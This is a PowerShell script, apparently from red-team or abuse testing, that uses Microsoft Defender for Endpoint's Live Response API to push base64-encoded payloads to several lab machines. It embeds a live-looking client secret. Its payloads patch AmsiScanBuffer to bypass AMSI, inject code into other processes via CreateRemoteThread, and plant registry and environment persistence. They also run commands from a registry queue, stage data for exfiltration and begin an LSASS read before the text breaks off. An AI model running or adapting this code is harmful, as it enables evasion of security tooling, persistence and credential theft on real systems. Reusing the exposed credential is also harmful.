$ErrorActionPreference = 'Continue'
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12

# Auth
$tenantId = 'a92a42cd-bf8c-46ba-aa4e-64cbc9e030d9'
$appId = '38c8e1eb-13be-4d80-9310-728d782c1e37'
$secret = 'wxi8Q~S6YWoJnvoEmeIKr4pyIcCHaQJTo3CdDcCD'

$body = @{
    grant_type    = 'client_credentials'
    client_id     = $appId
    client_secret = $secret
    scope         = 'https://api.securitycenter.microsoft.com/.default'
}
$tok = Invoke-RestMethod -Uri "https://login.microsoftonline.com/$tenantId/oauth2/v2.0/token" -Method POST -Body $body
$headers = @{ Authorization = "Bearer $($tok.access_token)" }
Write-Output "AUTH: OK ts=$(Get-Date -Format 'HH:mm:ss')"

$ws1 = 'ac8ab94c0766ec73e0a926b892885564e15e7ec5'
$ws2 = 'b0b5282ec14e5f05707d6c3154050610777bcbde'
$ws3 = 'fb01df395eef8fd24a0c85ecfea2ad485a3a295d'
$ws4 = '0eb5275e814daed7bd60d139a48e9fed6bc61d56'
$fs1 = '9f0a2563915460ec5ac4fe6e6fc3a7ae0e81cc8a'
$blackhat = 'e0d53a7597eb5d4ef6193a76076064e3c45c409e'

$machineNames = @{
    $ws1 = 'ws1'; $ws2 = 'ws2'; $ws3 = 'ws3'; $ws4 = 'ws4'; $fs1 = 'fs1'; $blackhat = 'blackhat'
}

$results = @{}

function Cancel-ActiveSessions($machineId) {
    try {
        $acts = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions?`$filter=machineId eq '$machineId' and status eq 'InProgress'" -Headers $headers -Method GET
        foreach ($a in $acts.value) {
            try { Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$($a.id)/cancel" -Headers $headers -Method POST -Body '{"Comment":"cleanup"}' -ContentType 'application/json' | Out-Null } catch {}
        }
    } catch {}
}

function Submit-LR($machineId, $scriptName, $args_val, $comment, $timeoutSec) {
    $commentVal = if ($comment) { $comment } else { "iter13b" }
    $waitMax = if ($timeoutSec) { $timeoutSec } else { 180 }
    $cmd = @{ type = 'RunScript'; params = @(@{ key = 'ScriptName'; value = $scriptName }) }
    if ($args_val) { $cmd.params += @{ key = 'Args'; value = $args_val } }
    $body = @{ Commands = @($cmd); Comment = $commentVal }
    $jsonBody = $body | ConvertTo-Json -Depth 5
    for ($attempt = 1; $attempt -le 5; $attempt++) {
        try {
            $resp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machines/$machineId/runliveresponse" `
                -Headers $headers -Method POST -Body $jsonBody -ContentType 'application/json'
            return @{ Success = $true; Response = $resp; Error = $null }
        } catch {
            $errBody = $null
            try { $stream = $_.Exception.Response.GetResponseStream(); $reader = New-Object System.IO.StreamReader($stream); $errBody = $reader.ReadToEnd() } catch {}
            $errMsg = "$($_.Exception.Message) BODY=$errBody"
            if ($errBody -match 'ActiveRequestAlreadyExists') {
                Cancel-ActiveSessions $machineId
                $backoff = [math]::Pow(2, $attempt) * 10
                Write-Output "  [RETRY $attempt] ActiveRequest -- cancelling, wait ${backoff}s..."
                Start-Sleep -Seconds $backoff
            } elseif ($errBody -match '429' -or $_.Exception.Message -match '429') {
                $backoff = [math]::Pow(2, $attempt) * 15
                Write-Output "  [RATE_LIMIT] 429 -- waiting ${backoff}s..."
                Start-Sleep -Seconds $backoff
            } else {
                return @{ Success = $false; Response = $null; Error = $errMsg }
            }
        }
    }
    return @{ Success = $false; Response = $null; Error = "MAX_RETRIES_EXHAUSTED" }
}

function Wait-LRResult($actionId, $timeoutSec) {
    $deadline = (Get-Date).AddSeconds($timeoutSec)
    while ((Get-Date) -lt $deadline) {
        try {
            $st = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$actionId" -Headers $headers -Method GET
            if ($st.status -in @('Succeeded','Failed','Cancelled','TimeOut')) { return @{ status = $st.status; id = $actionId } }
        } catch {}
        Start-Sleep -Seconds 8
    }
    return @{ status = 'TIMEOUT'; id = $actionId }
}

function Get-LROutput($actionId) {
    try {
        $dl = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/machineactions/$actionId/GetLiveResponseResultDownloadLink(index=0)" `
            -Headers $headers -Method GET
        $raw = Invoke-RestMethod -Uri $dl.value -Method GET
        $out = if ($raw.PSObject.Properties['script_output']) { $raw.script_output } else { $raw | Out-String }
        return $out -replace '\x00',''
    } catch {
        return "GET_OUTPUT_FAIL: $($_.Exception.Message)"
    }
}

function Run-Test($testName, $machineId, $scriptName, $args_val, $timeoutSec) {
    $wait = if ($timeoutSec) { $timeoutSec } else { 180 }
    Write-Output "[$testName] Starting on $($machineNames[$machineId])..."
    $sub = Submit-LR -machineId $machineId -scriptName $scriptName -args_val $args_val -comment "iter13b_$testName" -timeoutSec $wait
    if (-not $sub.Success) {
        $results[$testName] = @{ Status = 'SUBMIT_FAIL'; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = $sub.Error }
        Write-Output "[$testName] SUBMIT_FAIL: $($sub.Error)"
        return
    }
    $actionId = $sub.Response.id
    Write-Output "[$testName] ActionId=$actionId -- waiting (max ${wait}s)..."
    $final = Wait-LRResult -actionId $actionId -timeoutSec $wait
    $output = Get-LROutput -actionId $actionId
    $results[$testName] = @{ Status = $final.status; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = $output }
    Write-Output "[$testName] $($final.status) at $(Get-Date -Format 'HH:mm:ss')"
}

function Run-AH($testName, $kql) {
    Write-Output "[$testName] Running AH query..."
    try {
        $body = @{ Query = $kql } | ConvertTo-Json
        $resp = Invoke-RestMethod -Uri "https://api.securitycenter.microsoft.com/api/advancedqueries/run" `
            -Headers $headers -Method POST -Body $body -ContentType 'application/json'
        $rows = if ($resp.Results) { $resp.Results.Count } else { 0 }
        $output = "Rows=$rows`n"
        foreach ($row in ($resp.Results | Select-Object -First 10)) {
            $output += "  $($row | ConvertTo-Json -Compress)`n"
        }
        $results[$testName] = @{ Status = 'Succeeded'; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = $output }
        Write-Output "[$testName] Rows=$rows"
    } catch {
        $results[$testName] = @{ Status = 'FAIL'; Timestamp = (Get-Date -Format 'HH:mm:ss'); Output = $_.Exception.Message }
        Write-Output "[$testName] FAIL: $($_.Exception.Message)"
    }
}

# ============================================================
# Phase 0: Aggressive cleanup on ws2 (was blocked by session conflicts)
# ============================================================
Write-Output "`n=== PHASE 0: AGGRESSIVE CLEANUP ==="
foreach ($m in @($ws1, $ws2, $ws3, $ws4, $fs1, $blackhat)) {
    Cancel-ActiveSessions $m
    Write-Output "Cleaned $($machineNames[$m])"
}
Start-Sleep -Seconds 30

# ============================================================
# Test 1: INJECT_DEEP_WS2 -- retry the injection deep dive
# All 13 access masks on parent SenseIR + 8 non-PPL targets + CRT
# ============================================================
Write-Output "`n=== TEST 1: INJECTION DEEP DIVE (ws2 retry) ==="

$injectPayload = @'
$out = ""
$out += "[INJECT_DEEP]`n"

# AMSI bypass first (ws2 RT=False but still needed for Add-Type)
try {
    $amsi = [System.Runtime.InteropServices.Marshal]
    $win32 = Add-Type -MemberDefinition @"
[DllImport("kernel32.dll")] public static extern IntPtr GetModuleHandle(string m);
[DllImport("kernel32.dll")] public static extern IntPtr GetProcAddress(IntPtr h, string p);
[DllImport("kernel32.dll")] public static extern bool VirtualProtect(IntPtr a, UIntPtr s, uint n, out uint o);
"@ -Name "K32_INJ" -Namespace "Win32_INJ" -PassThru

    $h = $win32::GetModuleHandle("amsi.dll")
    $a = $win32::GetProcAddress($h, "AmsiScanBuffer")
    $old = 0
    $win32::VirtualProtect($a, [UIntPtr]6, 0x40, [ref]$old) | Out-Null
    $patch = [byte[]](0xB8, 0x57, 0x00, 0x07, 0x80, 0xC3)
    [System.Runtime.InteropServices.Marshal]::Copy($patch, 0, $a, 6)
    $out += "  AMSI=BYPASSED`n"
} catch {
    $out += "  AMSI=FAIL $_`n"
}

# Add-Type for injection APIs
try {
    $inject = Add-Type -MemberDefinition @"
[DllImport("kernel32.dll", SetLastError=true)] public static extern IntPtr OpenProcess(uint a, bool i, int p);
[DllImport("kernel32.dll", SetLastError=true)] public static extern IntPtr VirtualAllocEx(IntPtr h, IntPtr a, uint s, uint t, uint p);
[DllImport("kernel32.dll", SetLastError=true)] public static extern bool WriteProcessMemory(IntPtr h, IntPtr b, byte[] buf, uint s, out int w);
[DllImport("kernel32.dll", SetLastError=true)] public static extern bool ReadProcessMemory(IntPtr h, IntPtr b, byte[] buf, uint s, out int r);
[DllImport("kernel32.dll", SetLastError=true)] public static extern IntPtr CreateRemoteThread(IntPtr h, IntPtr a, uint s, IntPtr f, IntPtr p, uint fl, out int t);
[DllImport("kernel32.dll", SetLastError=true)] public static extern bool VirtualFreeEx(IntPtr h, IntPtr a, uint s, uint t);
[DllImport("kernel32.dll")] public static extern bool CloseHandle(IntPtr h);
[DllImport("kernel32.dll")] public static extern uint WaitForSingleObject(IntPtr h, uint ms);
[DllImport("kernel32.dll")] public static extern IntPtr GetProcAddress(IntPtr h, string p);
[DllImport("kernel32.dll")] public static extern IntPtr GetModuleHandle(string m);
"@ -Name "INJ" -Namespace "Win32_INJ2" -PassThru
    $out += "  ADD_TYPE=OK`n"
} catch {
    $out += "  ADD_TYPE=FAIL $_`n"
}

# 1. Parent SenseIR injection attempt (every access mask)
$myPid = $PID
$parentPid = (Get-CimInstance Win32_Process -Filter "ProcessId=$myPid").ParentProcessId
$out += "  PARENT_PID=$parentPid (SenseIR)`n"

$masks = @(
    @{Name='PROCESS_ALL_ACCESS'; Val=0x1FFFFF},
    @{Name='PROCESS_VM_WRITE'; Val=0x0020},
    @{Name='PROCESS_VM_READ'; Val=0x0010},
    @{Name='PROCESS_VM_OPERATION'; Val=0x0008},
    @{Name='PROCESS_CREATE_THREAD'; Val=0x0002},
    @{Name='PROCESS_QUERY_INFORMATION'; Val=0x0400},
    @{Name='PROCESS_QUERY_LIMITED_INFORMATION'; Val=0x1000},
    @{Name='PROCESS_DUP_HANDLE'; Val=0x0040},
    @{Name='PROCESS_SUSPEND_RESUME'; Val=0x0800},
    @{Name='PROCESS_TERMINATE'; Val=0x0001},
    @{Name='SYNCHRONIZE'; Val=0x100000},
    @{Name='READ_CONTROL'; Val=0x20000},
    @{Name='WRITE_DAC'; Val=0x40000}
)

foreach ($m in $masks) {
    $h = $inject::OpenProcess($m.Val, $false, $parentPid)
    $err = [System.Runtime.InteropServices.Marshal]::GetLastWin32Error()
    $ok = $h -ne [IntPtr]::Zero
    if ($ok) { $inject::CloseHandle($h) | Out-Null }
    $out += "  PARENT_$($m.Name)=$( if($ok){'OK'}else{"DENIED(err=$err)"} )`n"
}

# 2. Non-PPL target injection with FULL CHAIN (alloc->write->read verify->CRT->free)
$myPid = $PID
$targets = Get-Process -ErrorAction SilentlyContinue |
    Where-Object { $_.Id -ne $myPid -and $_.ProcessName -notin @('System','Idle','csrss','smss','services','lsass','MsSense','SenseIR','wininit','winlogon','dwm') } |
    Select-Object -First 6

$out += "  NON_PPL_TARGETS=$($targets.Count)`n"

foreach ($t in $targets) {
    $h = $inject::OpenProcess(0x1FFFFF, $false, $t.Id)
    $err = [System.Runtime.InteropServices.Marshal]::GetLastWin32Error()
    $ok = $h -ne [IntPtr]::Zero
    if (-not $ok) {
        $out += "  TARGET_$($t.ProcessName)_$($t.Id)=OPEN_FAIL(err=$err)`n"
        continue
    }

    # VirtualAllocEx
    $addr = $inject::VirtualAllocEx($h, [IntPtr]::Zero, 4096, 0x3000, 0x40)
    if ($addr -eq [IntPtr]::Zero) {
        $out += "  TARGET_$($t.ProcessName)_$($t.Id)=ALLOC_FAIL(err=$([System.Runtime.InteropServices.Marshal]::GetLastWin32Error()))`n"
        $inject::CloseHandle($h) | Out-Null
        continue
    }

    # WriteProcessMemory -- NOP sled + RET (benign)
    $shellcode = [byte[]](0x90, 0x90, 0x90, 0x90, 0xC3, 0xCC, 0xCC, 0xCC)
    $written = 0
    $wOk = $inject::WriteProcessMemory($h, $addr, $shellcode, [uint32]$shellcode.Length, [ref]$written)

    # ReadProcessMemory -- verify
    $readBuf = [byte[]]::new(8)
    $read = 0
    $rOk = $inject::ReadProcessMemory($h, $addr, $readBuf, 8, [ref]$read)
    $match = ($readBuf[0] -eq 0x90 -and $readBuf[4] -eq 0xC3)

    # CreateRemoteThread -- execute the NOP+RET sled (kernel32!Sleep as alternative)
    $crtResult = "SKIPPED"
    try {
        $threadId = 0
        $tHandle = $inject::CreateRemoteThread($h, [IntPtr]::Zero, 0, $addr, [IntPtr]::Zero, 0, [ref]$threadId)
        $crtErr = [System.Runtime.InteropServices.Marshal]::GetLastWin32Error()
        if ($tHandle -ne [IntPtr]::Zero) {
            $inject::WaitForSingleObject($tHandle, 5000) | Out-Null
            $inject::CloseHandle($tHandle) | Out-Null
            $crtResult = "OK(tid=$threadId)"
        } else {
            $crtResult = "FAIL(err=$crtErr)"
        }
    } catch {
        $crtResult = "ERR=$_"
    }

    # VirtualFreeEx
    $inject::VirtualFreeEx($h, $addr, 0, 0x8000) | Out-Null
    $inject::CloseHandle($h) | Out-Null

    $out += "  TARGET_$($t.ProcessName)_$($t.Id)=ALLOC_OK WRITE=$written READ_MATCH=$match CRT=$crtResult`n"
}

# 3. Self-injection (inject into own process -- always works)
$out += "  [SELF_INJECT]`n"
$selfH = $inject::OpenProcess(0x1FFFFF, $false, $myPid)
$selfAddr = $inject::VirtualAllocEx($selfH, [IntPtr]::Zero, 4096, 0x3000, 0x40)
$selfCode = [byte[]](0x90, 0x90, 0x90, 0x90, 0xC3)
$sw = 0
$inject::WriteProcessMemory($selfH, $selfAddr, $selfCode, [uint32]$selfCode.Length, [ref]$sw) | Out-Null
$selfTid = 0
$selfThread = $inject::CreateRemoteThread($selfH, [IntPtr]::Zero, 0, $selfAddr, [IntPtr]::Zero, 0, [ref]$selfTid)
if ($selfThread -ne [IntPtr]::Zero) {
    $inject::WaitForSingleObject($selfThread, 3000) | Out-Null
    $inject::CloseHandle($selfThread) | Out-Null
    $out += "  SELF_CRT=OK tid=$selfTid`n"
} else {
    $out += "  SELF_CRT=FAIL err=$([System.Runtime.InteropServices.Marshal]::GetLastWin32Error())`n"
}
$inject::VirtualFreeEx($selfH, $selfAddr, 0, 0x8000) | Out-Null
$inject::CloseHandle($selfH) | Out-Null

Write-Output $out
'@

$b64inject = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($injectPayload))
Run-Test -testName "INJECT_DEEP_WS2" -machineId $ws2 -scriptName "st3_b64exec.ps1" -args_val $b64inject -timeoutSec 180

Start-Sleep -Seconds 15

# ============================================================
# Test 2: SHELL_WS2 -- interactive shell capabilities on ws2
# ============================================================
Write-Output "`n=== TEST 2: INTERACTIVE SHELL (ws2 retry) ==="

$shellPayload = @'
$out = ""
$out += "[INTERACTIVE_SHELL_WS2]`n"

# 1. Read previous transcripts (side channel)
$outDir = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs"
$transcripts = Get-ChildItem $outDir -Filter "PSScript_Transcript_*" -ErrorAction SilentlyContinue | Sort-Object LastWriteTime -Descending | Select-Object -First 5
$out += "  PREV_TRANSCRIPTS=$($transcripts.Count)`n"
foreach ($t in $transcripts) {
    $lines = Get-Content $t.FullName -ErrorAction SilentlyContinue | Select-Object -First 15
    $cmdLine = $lines | Select-String 'Host Application' | Select-Object -First 1
    $out += "    $($t.Name) SIZE=$($t.Length) MOD=$($t.LastWriteTime.ToString('HH:mm:ss'))`n"
    if ($cmdLine) { $out += "      CMD=$($cmdLine.Line.Substring(0, [Math]::Min($cmdLine.Line.Length, 200)))`n" }
}

# 2. Check for iter13 state file (cross-session persistence)
$stateFile = "$outDir\iter13_state.json"
$stateExists = Test-Path $stateFile
$out += "  ITER13_STATE_EXISTS=$stateExists`n"
if ($stateExists) {
    $state = Get-Content $stateFile -Raw | ConvertFrom-Json
    $out += "  STATE_COUNTER=$($state.counter) LAST=$($state.last_update)`n"
}

# 3. File persistence - write state
$counter = if ($stateExists) { $state.counter + 1 } else { 1 }
$stateObj = @{ counter = $counter; last_update = (Get-Date -Format 'yyyy-MM-dd HH:mm:ss'); machine = $env:COMPUTERNAME; iter = 'iter13b' } | ConvertTo-Json
$stateObj | Set-Content $stateFile -Force
$out += "  STATE_WRITTEN=True COUNTER=$counter`n"

# 4. Registry persistence
$regPath = 'HKLM:\SOFTWARE\iter13_shell'
if (Test-Path $regPath) {
    $regCounter = (Get-ItemProperty $regPath -Name counter -ErrorAction SilentlyContinue).counter
    $out += "  REG_PREV_COUNTER=$regCounter`n"
}
New-Item -Path $regPath -Force | Out-Null
Set-ItemProperty -Path $regPath -Name counter -Value $counter -Force
Set-ItemProperty -Path $regPath -Name timestamp -Value (Get-Date -Format 'yyyy-MM-dd HH:mm:ss') -Force
$out += "  REG_COUNTER=$counter`n"

# 5. Check canaries from other iterations
$canaries = @('canary_iter10.txt', 'canary_r3.txt', 'chain_test.txt')
foreach ($c in $canaries) {
    $cp = Join-Path $outDir $c
    if (Test-Path $cp) {
        $content = Get-Content $cp -Raw -ErrorAction SilentlyContinue
        $out += "  CANARY_$c=$content`n"
    }
}

# 6. Named pipe creation (IPC)
$pipeName = "iter13b_shell_$([System.Diagnostics.Process]::GetCurrentProcess().Id)"
try {
    $pipe = New-Object System.IO.Pipes.NamedPipeServerStream($pipeName, [System.IO.Pipes.PipeDirection]::InOut, 1, [System.IO.Pipes.PipeTransmissionMode]::Byte, [System.IO.Pipes.PipeOptions]::Asynchronous)
    $out += "  NAMED_PIPE=$pipeName CREATED=True`n"
    $pipe.Dispose()
} catch {
    $out += "  NAMED_PIPE=FAIL $_`n"
}

# 7. TCP listener
try {
    $port = 55192
    $listener = New-Object System.Net.Sockets.TcpListener([System.Net.IPAddress]::Any, $port)
    $listener.Start()
    $out += "  TCP_LISTENER=OK PORT=$port`n"
    $listener.Stop()
} catch {
    $out += "  TCP_LISTENER=FAIL $_`n"
}

# 8. Check other files in PSScriptOutputs and Downloads
$dlDir = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Downloads"
$dlExists = Test-Path $dlDir
$out += "  DOWNLOADS_DIR_EXISTS=$dlExists`n"
if ($dlExists) {
    $dlFiles = Get-ChildItem $dlDir -ErrorAction SilentlyContinue | Select-Object -First 10
    $out += "  DOWNLOADS_FILES=$($dlFiles.Count)`n"
    foreach ($f in $dlFiles) {
        $out += "    $($f.Name) SIZE=$($f.Length) MOD=$($f.LastWriteTime.ToString('HH:mm:ss'))`n"
    }
}

Write-Output $out
'@

$b64shell = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($shellPayload))
Run-Test -testName "SHELL_WS2" -machineId $ws2 -scriptName "st3_b64exec.ps1" -args_val $b64shell -timeoutSec 180

Start-Sleep -Seconds 15

# ============================================================
# Test 3: INJECT_WS4 -- injection on Win11 (RT=True, no Add-Type)
# Pure-PS approach: use existing NtCreateThreadEx from iter12
# ============================================================
Write-Output "`n=== TEST 3: INJECTION WS4 (pure-PS approach) ==="

# Since Add-Type crashes on ws4 (AMSI), use pure-PS reflection
$injectWs4Payload = @'
$out = ""
$out += "[INJECT_WS4_PURE_PS]`n"

# Try reflection-only approach to call kernel32
$myPid = $PID
$parentPid = (Get-CimInstance Win32_Process -Filter "ProcessId=$myPid" -ErrorAction SilentlyContinue).ParentProcessId
$out += "  MY_PID=$myPid PARENT=$parentPid`n"

# Get process list and their protection levels
$procs = Get-Process -ErrorAction SilentlyContinue | Where-Object { $_.Id -ne 0 -and $_.Id -ne 4 } | Select-Object -First 20
$out += "  TOTAL_PROCS=$($procs.Count)`n"

foreach ($p in $procs) {
    try {
        $handle = $p.Handle
        $ws = [math]::Round($p.WorkingSet64 / 1MB, 1)
        $out += "  PROC=$($p.ProcessName) PID=$($p.Id) WS=${ws}MB HANDLE_OK=True`n"
    } catch {
        $out += "  PROC=$($p.ProcessName) PID=$($p.Id) HANDLE_OK=False ERR=$($_.Exception.Message.Substring(0, [Math]::Min($_.Exception.Message.Length, 80)))`n"
    }
}

# Check which processes we can Get-Process .Handle on (no Add-Type needed)
$accessible = @()
$protected = @()
foreach ($p in (Get-Process -ErrorAction SilentlyContinue | Where-Object { $_.Id -gt 4 })) {
    try {
        $h = $p.Handle
        $accessible += "$($p.ProcessName)($($p.Id))"
    } catch {
        $protected += "$($p.ProcessName)($($p.Id))"
    }
}
$out += "  ACCESSIBLE_PROCS=$($accessible.Count)`n"
$out += "  PROTECTED_PROCS=$($protected.Count)`n"
$out += "  ACCESSIBLE_LIST=$($accessible -join ',')`n"
$out += "  PROTECTED_LIST=$($protected -join ',')`n"

Write-Output $out
'@

$b64injectWs4 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($injectWs4Payload))
Run-Test -testName "INJECT_WS4" -machineId $ws4 -scriptName "st3_b64exec.ps1" -args_val $b64injectWs4 -timeoutSec 120

Start-Sleep -Seconds 15

# ============================================================
# Test 4: MEMORY_OPS_WS2 -- In-memory-only operations
# Prove we can operate entirely in memory without re-uploading
# ============================================================
Write-Output "`n=== TEST 4: MEMORY-ONLY OPS (ws2) ==="

$memPayload = @'
$out = ""
$out += "[MEMORY_ONLY_OPS]`n"

# 1. Read the iter13 state file (proves cross-session memory)
$stateFile = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs\iter13_state.json"
if (Test-Path $stateFile) {
    $state = Get-Content $stateFile -Raw | ConvertFrom-Json
    $out += "  STATE_READ_OK=True COUNTER=$($state.counter) LAST=$($state.last_update) MACHINE=$($state.machine)`n"
} else {
    $out += "  STATE_READ_OK=False`n"
}

# 2. Registry-based command queue (read command, execute, write result)
$regCmd = 'HKLM:\SOFTWARE\iter13_shell'
if (Test-Path $regCmd) {
    $counter = (Get-ItemProperty $regCmd -Name counter -ErrorAction SilentlyContinue).counter
    $ts = (Get-ItemProperty $regCmd -Name timestamp -ErrorAction SilentlyContinue).timestamp
    $out += "  REG_CMD_READ=True COUNTER=$counter TS=$ts`n"
}

# 3. Execute arbitrary command from registry (simulates command queue)
Set-ItemProperty -Path $regCmd -Name 'cmd_input' -Value 'whoami /all' -Force
$cmdInput = (Get-ItemProperty $regCmd -Name cmd_input).cmd_input
$cmdResult = Invoke-Expression $cmdInput 2>&1 | Out-String
Set-ItemProperty -Path $regCmd -Name 'cmd_output' -Value $cmdResult.Substring(0, [Math]::Min($cmdResult.Length, 500)) -Force
Set-ItemProperty -Path $regCmd -Name 'cmd_timestamp' -Value (Get-Date -Format 'yyyy-MM-dd HH:mm:ss') -Force
$out += "  CMD_EXEC=$cmdInput`n"
$out += "  CMD_RESULT_LEN=$($cmdResult.Length)`n"
$out += "  CMD_RESULT_PREVIEW=$($cmdResult.Substring(0, [Math]::Min($cmdResult.Length, 200)))`n"

# 4. File-based command channel (PSScriptOutputs persistence)
$outDir = "C:\ProgramData\Microsoft\Windows Defender Advanced Threat Protection\Temp\PSScriptOutputs"
$cmdFile = "$outDir\iter13_cmd_queue.txt"
"GET_SYSTEMINFO" | Set-Content $cmdFile -Force
$readBack = Get-Content $cmdFile -Raw
$out += "  FILE_CMD_CHANNEL=OK WROTE_AND_READ=$readBack`n"

# 5. Environment variable persistence
[Environment]::SetEnvironmentVariable("ITER13_TOKEN", "MEM_OPS_$(Get-Date -Format 'HHmmss')", "Machine")
$envVal = [Environment]::GetEnvironmentVariable("ITER13_TOKEN", "Machine")
$out += "  ENV_TOKEN=$envVal`n"

# 6. In-memory assembly loading (no disk touch)
try {
    $assembly = [System.Reflection.Assembly]::Load("System.Management")
    $out += "  INMEM_ASSEMBLY=$($assembly.FullName)`n"

    # Use WMI entirely in-memory
    $os = Get-CimInstance Win32_OperatingSystem
    $out += "  INMEM_WMI_OS=$($os.Caption) BUILD=$($os.BuildNumber) FREE_RAM=$([math]::Round($os.FreePhysicalMemory/1MB,1))GB`n"
} catch {
    $out += "  INMEM_ASSEMBLY=FAIL $_`n"
}

# 7. Prove we can chain operations: read→process→write→exfil
$chainData = @{
    step1 = "read_registry"
    step2 = "process_data"
    step3 = "write_result"
    step4 = "ready_for_exfil"
    hostname = $env:COMPUTERNAME
    timestamp = (Get-Date -Format 'o')
    pid = $PID
}
$chainJson = $chainData | ConvertTo-Json
$chainFile = "$outDir\iter13_chain_result.json"
$chainJson | Set-Content $chainFile -Force
$out += "  CHAIN_COMPLETE=True FILE=$chainFile`n"

Write-Output $out
'@

$b64mem = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($memPayload))
Run-Test -testName "MEMOPS_WS2" -machineId $ws2 -scriptName "st3_b64exec.ps1" -args_val $b64mem -timeoutSec 120

Start-Sleep -Seconds 15

# ============================================================
# Test 5: AH_ALERTS fix (KQL syntax) + comprehensive OPSEC
# ============================================================
Write-Output "`n=== TEST 5: AH ALERTS (fixed KQL) ==="

# Fix: Use AlertEvidence join instead of AlertInfo which needs M365D
Run-AH -testName "AH_ALERTS_FIXED" -kql @"
DeviceAlertEvents
| where Timestamp > ago(24h)
| summarize AlertCount=count() by DeviceName, Title, Category, Severity
| order by AlertCount desc
| take 20
"@

Start-Sleep -Seconds 5

# ============================================================
# Test 6: EXEC_METHODS_FS1 -- execution methods on Server 2022
# ============================================================
Write-Output "`n=== TEST 6: EXECUTION METHODS (fs1) ==="

$execFs1Payload = @'
$out = ""
$out += "[EXEC_METHODS_FS1]`n"

# M1: Direct PS
$out += "  M1_DIRECT_PS=OK PID=$PID`n"

# M2: ScriptBlock
$sb = [ScriptBlock]::Create('Write-Output "M2_SCRIPTBLOCK_OK"')
$m2 = & $sb
$out += "  M2_SCRIPTBLOCK=$m2`n"

# M3: IEX
$m3 = Invoke-Expression 'Write-Output "M3_IEX_OK"'
$out += "  M3_IEX=$m3`n"

# M4: cmd.exe
$m4 = cmd.exe /c "echo M4_CMD_OK" 2>&1
$out += "  M4_CMD=$($m4.Trim())`n"

# M5: Nested powershell.exe
$m5 = powershell.exe -NoProfile -Command "Write-Output 'M5_NESTED_PS_OK'" 2>&1
$out += "  M5_NESTED_PS=$($m5.Trim())`n"

# M6: .NET Process::Start
$psi = New-Object System.Diagnostics.ProcessStartInfo
$psi.FileName = "cmd.exe"
$psi.Arguments = "/c echo M6_DOTNET_PROCESS_OK"
$psi.RedirectStandardOutput = $true
$psi.UseShellExecute = $false
$psi.CreateNoWindow = $true
$p = [System.Diagnostics.Process]::Start($psi)
$m6 = $p.StandardOutput.ReadToEnd()
$p.WaitForExit()
$out += "  M6_DOTNET_PROCESS=$($m6.Trim()) EXIT=$($p.ExitCode)`n"

# M7: WMI Process Create
$tempOut = "$env:TEMP\m7_wmi_$PID.txt"
$wmi = Invoke-CimMethod -ClassName Win32_Process -MethodName Create -Arguments @{ CommandLine = "cmd.exe /c echo M7_WMI_OK > $tempOut" }
$out += "  M7_WMI_CREATE=PID=$($wmi.ProcessId) RET=$($wmi.ReturnValue)`n"
Start-Sleep -Seconds 2
if (Test-Path $tempOut) {
    $out += "  M7_WMI_OUTPUT=$(Get-Content $tempOut -Raw).Trim()`n"
    Remove-Item $tempOut -Force
}

# M8: Start-Process
$tempOut2 = "$env:TEMP\m8_sp_$PID.txt"
Start-Process -FilePath "cmd.exe" -ArgumentList "/c echo M8_START_PROCESS_OK > $tempOut2" -NoNewWindow -Wait
if (Test-Path $tempOut2) {
    $out += "  M8_START_PROCESS=$(Get-Content $tempOut2 -Raw).Trim()`n"
    Remove-Item $tempOut2 -Force
}

# M9: EncodedCommand
$encCmd = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes('Write-Output "M9_ENCODED_OK"'))
$m9 = powershell.exe -NoProfile -EncodedCommand $encCmd 2>&1
$out += "  M9_ENCODED_CMD=$($m9.Trim())`n"

# M10: Scheduled Task
$taskName = "iter13b_m10_$PID"
$tempOut3 = "$env:TEMP\m10_st_$PID.txt"
schtasks.exe /Create /TN $taskName /TR "cmd.exe /c echo M10_SCHTASK_OK > $tempOut3" /SC ONCE /ST 00:00 /F /RU SYSTEM 2>&1 | Out-Null
schtasks.exe /Run /TN $taskName /I 2>&1 | Out-Null
Start-Sleep -Seconds 3
if (Test-Path $tempOut3) {
    $out += "  M10_SCHTASK=$(Get-Content $tempOut3 -Raw).Trim()`n"
    Remove-Item $tempOut3 -Force
} else {
    $out += "  M10_SCHTASK=OUTPUT_PENDING`n"
}
schtasks.exe /Delete /TN $taskName /F 2>&1 | Out-Null

# Server-specific checks
$out += "  OS=$((Get-CimInstance Win32_OperatingSystem).Caption)`n"
$out += "  DOMAIN=$(([System.DirectoryServices.ActiveDirectory.Domain]::GetCurrentDomain()).Name)`n" 2>$null
$out += "  ROLES=$(Get-WindowsFeature | Where-Object Installed | Select-Object -First 10 -ExpandProperty Name)`n" 2>$null

Write-Output $out
'@

$b64execFs1 = [Convert]::ToBase64String([System.Text.Encoding]::Unicode.GetBytes($execFs1Payload))
Run-Test -testName "EXEC_METHODS_FS1" -machineId $fs1 -scriptName "st3_b64exec.ps1" -args_val $b64execFs1 -timeoutSec 180

Start-Sleep -Seconds 15

# ============================================================
# Test 7: LSASS_READ_WS2 -- in-memory LSASS read without dump
# Pure-PS LSASS reading via WMI/registry (no Add-Type crash risk)
# ============================================================
Write-Output "`n=== TEST 7: LSASS IN-MEMORY READ (ws2) ==="

$lsassPayload = @'
$out = ""
$out += "[LSASS_READ_WS2]`n"

# AMSI bypass first
try {
    Add-Type -MemberDefinition @"
[DllImport("kernel32.dll")] public static extern IntPtr GetModuleHandle(string m);
[DllImport("kernel32.dll")] public static extern IntPtr GetProcAddress(IntPtr h, string p);
